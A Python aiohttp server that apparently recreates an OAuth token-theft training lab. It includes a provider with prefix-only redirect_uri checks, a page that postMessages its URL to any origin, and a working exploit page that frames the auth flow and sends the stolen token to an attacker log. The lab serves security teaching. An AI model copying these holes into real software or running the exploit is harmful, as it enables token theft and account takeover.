#!/usr/bin/env python3
"""
═══════════════════════════════════════════════════════════════════════════
 Lab: "Stealing OAuth access tokens via a proxy page"  (EXPERT)

 Three hosts on one port (routed by Host header):
   • blog.lvh.me:4500      — the client application
   • social.lvh.me:4500    — the OAuth provider (implicit flow)
   • exploit.lvh.me:4500   — the attacker's exploit server (access log)

 The chain (exactly like the lab):
   1. The OAuth service validates redirect_uri by PREFIX only and never
      normalizes the path → directory traversal
      (/oauth-callback/../post/comment/comment-form) passes.
   2. The blog's comment form is served as an iframe page whose script
      postMessages window.location.href — INCLUDING THE URL FRAGMENT —
      to its parent window with targetOrigin '*' (any origin).
   3. The attacker hosts an iframe of the /auth request (implicit flow) with
      the traversal redirect_uri → the token lands in the comment-form page's
      fragment inside the attacker's page → the postMessage hands the full
      href (token included) to the attacker's script → logged.
   4. GET /me with the stolen Bearer token → the admin's API key.
═══════════════════════════════════════════════════════════════════════════
"""

import os
import secrets

from aiohttp import web

PORT = int(os.environ.get("PORT", "4000"))
BLOG_HOST = os.environ.get("BLOG_HOST", "blog.lvh.me:4500")
SOCIAL_HOST = os.environ.get("SOCIAL_HOST", "social.lvh.me:4500")
EXPLOIT_HOST = os.environ.get("EXPLOIT_HOST", "exploit.lvh.me:4500")
CLIENT_ID = "lab-blog-client"
ADMIN_API_KEY = os.environ.get("ADMIN_API_KEY", "admin-api-key-proxy-9d2f")

BLOG_ORIGIN = f"http://{BLOG_HOST}"
SOCIAL_ORIGIN = f"http://{SOCIAL_HOST}"
EXPLOIT_ORIGIN = f"http://{EXPLOIT_HOST}"

SOCIAL_USERS = {"wiener": {"password": "peter", "fullname": "Peter Wiener",
                           "apikey": "wiener-api-key-000"},
                "admin": {"password": "adminpass", "fullname": "Administrator",
                          "apikey": ADMIN_API_KEY}}
SOCIAL_SESSIONS = {}
ACCESS_TOKENS = {}
BLOG_SESSIONS = {}
ACCESS_LOG = []


def esc(s):
    return (str(s).replace("&", "&amp;").replace("<", "&lt;")
             .replace(">", "&gt;"))


def page(body):
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<style>body{{font-family:Arial;margin:40px}}a{{color:#0d6e93}}</style></head><body>{body}</body></html>"""


# ── blog ───────────────────────────────────────────────────────────────────
async def blog_home(request):
    sid = request.cookies.get("blog_session")
    user = BLOG_SESSIONS.get(sid)
    if user:
        body = (f"<h1>Blog</h1><p>Logged in as <b>{esc(user)}</b>. "
                f"<a href='/logout'>Log out</a></p>")
    else:
        body = ("<h1>Blog</h1><p><a href='/social-login'>Log in with social media</a></p>")
    return web.Response(text=page(body + "<ul>"
                                  "<li><a href='/post?postId=1'>Post 1</a></li></ul>"),
                         content_type="text/html")


async def social_login(request):
    q = (f"client_id={CLIENT_ID}&redirect_uri={BLOG_ORIGIN}/oauth-callback"
         f"&response_type=token&scope=openid%20profile%20email&nonce=12345")
    return web.HTTPFound(f"{SOCIAL_ORIGIN}/auth?{q}")


async def blog_post(request):
    """A blog post — the comment form is embedded as an IFRAME (like the lab)."""
    return web.Response(text=page(
        "<h1>Blog post</h1><p>Post body…</p>"
        f"<iframe src='{BLOG_ORIGIN}/post/comment/comment-form'></iframe>"),
        content_type="text/html")


async def comment_form(request):
    """The comment form IFRAME page — the PROXY PAGE of the lab title.

    ⚠ VULNERABLE: postMessages window.location.href (INCLUDING THE URL
    FRAGMENT — where the implicit-flow access token lives) to its parent
    window with targetOrigin '*' (any origin). When this page is framed by
    the attacker's exploit, the attacker's script receives the full URL,
    token and all."""
    return web.Response(text="""<!DOCTYPE html><html><head><meta charset="utf-8">
</head><body>
<h3>Leave a comment</h3>
<textarea></textarea>
<script>
    // posts the full href (including any #fragment) to the parent window,
    // regardless of who the parent is (targetOrigin '*')
    window.parent.postMessage({data: window.location.href}, '*');
</script>
</body></html>""", content_type="text/html")


async def oauth_callback(request):
    return web.Response(text=page("<h1>OAuth callback</h1>"
                                  "<p>The access token is in the URL fragment.</p>"),
                         content_type="text/html")


async def blog_logout(request):
    resp = web.HTTPFound("/")
    resp.del_cookie("blog_session")
    return resp


async def submit_apikey(request):
    data = await request.post()
    key = data.get("answer", "")
    if key == ADMIN_API_KEY:
        return web.Response(text=page("<h1>Congratulations, you solved the lab!</h1>"),
                             content_type="text/html")
    return web.Response(text=page("<p>Incorrect key.</p>"), content_type="text/html")


# ── social network ─────────────────────────────────────────────────────────
async def social_auth(request):
    """Authorization endpoint (implicit flow).

    ⚠ redirect_uri validated by PREFIX only (the blog's origin) with NO path
    normalization → /oauth-callback/../post/comment/comment-form passes and
    the token fragment lands on the comment-form page."""
    redirect_uri = request.query.get("redirect_uri", "")
    response_type = request.query.get("response_type", "code")
    scope = request.query.get("scope", "openid profile email")

    if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
        return web.Response(status=400, text="redirect_uri not allowed")

    sid = request.cookies.get("social_session")
    user = SOCIAL_SESSIONS.get(sid)
    if not user:
        return web.Response(status=401, text="no social session")

    if response_type == "token":
        token = secrets.token_hex(16)
        ACCESS_TOKENS[token] = user
        return web.HTTPFound(f"{redirect_uri}#access_token={token}"
                             f"&token_type=Bearer&expires_in=3600&scope={scope}")
    code = secrets.token_hex(16)
    return web.HTTPFound(f"{redirect_uri}?code={code}")


async def social_login_do(request):
    data = await request.post()
    u, p = data.get("username", ""), data.get("password", "")
    if SOCIAL_USERS.get(u, {}).get("password") == p:
        sid = secrets.token_hex(16)
        SOCIAL_SESSIONS[sid] = u
        resp = web.HTTPFound("/")
        resp.set_cookie("social_session", sid, httponly=True)
        return resp
    return web.Response(status=401, text="invalid social credentials")


async def me(request):
    authz = request.headers.get("Authorization", "")
    if not authz.startswith("Bearer "):
        return web.json_response({"error": "invalid_token"}, status=401)
    user = ACCESS_TOKENS.get(authz[len("Bearer "):])
    if not user:
        return web.json_response({"error": "invalid_token"}, status=401)
    u = SOCIAL_USERS[user]
    return web.json_response({
        "sub": user, "username": user, "fullname": u["fullname"],
        "email": f"{user}@lab.net", "apikey": u["apikey"]})


# ── exploit server ─────────────────────────────────────────────────────────
@web.middleware
async def exploit_log_middleware(request, handler):
    if request.host.startswith("exploit") and request.path != "/log":
        ACCESS_LOG.append(request.path_qs)
    return await handler(request)


async def exploit_page(request):
    """GET /exploit — the iframe + listener script (as in the solution)."""
    return web.Response(text="""<!DOCTYPE html><html><head><meta charset="utf-8">
</head><body>
<iframe src="http://SOCIALHOST/auth?client_id=lab-blog-client&redirect_uri=http://BLOGHOST/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email"></iframe>
<script>
    window.addEventListener('message', function(e) {
        fetch("/" + encodeURIComponent(e.data.data))
    }, false)
</script>
</body></html>""".replace("SOCIALHOST", SOCIAL_HOST).replace("BLOGHOST", BLOG_HOST),
        content_type="text/html")


async def exploit_log(request):
    entries = "".join(f"<li>{esc(e)}</li>" for e in ACCESS_LOG)
    return web.Response(text=page(f"<h1>Access log</h1><ul>{entries}</ul>"),
                         content_type="text/html")


def build_app():
    app = web.Application(middlewares=[exploit_log_middleware])
    # blog
    app.router.add_get("/", blog_home)
    app.router.add_get("/social-login", social_login)
    app.router.add_get("/post", blog_post)
    app.router.add_get("/post/comment/comment-form", comment_form)  # ⚠ proxy page
    app.router.add_get("/oauth-callback", oauth_callback)
    app.router.add_get("/logout", blog_logout)
    app.router.add_post("/submit-solution", submit_apikey)
    # social
    app.router.add_get("/auth", social_auth)
    app.router.add_post("/social-login-do", social_login_do)
    app.router.add_get("/me", me)
    # exploit
    app.router.add_get("/exploit", exploit_page)
    app.router.add_get("/log", exploit_log)
    return app


def main():
    print(f"[lab] blog: {BLOG_ORIGIN}  social: {SOCIAL_ORIGIN}  exploit: {EXPLOIT_ORIGIN}")
    print(f"[lab] admin api key: {ADMIN_API_KEY}")
    web.run_app(build_app(), host="0.0.0.0", port=PORT, print=None)


if __name__ == "__main__":
    main()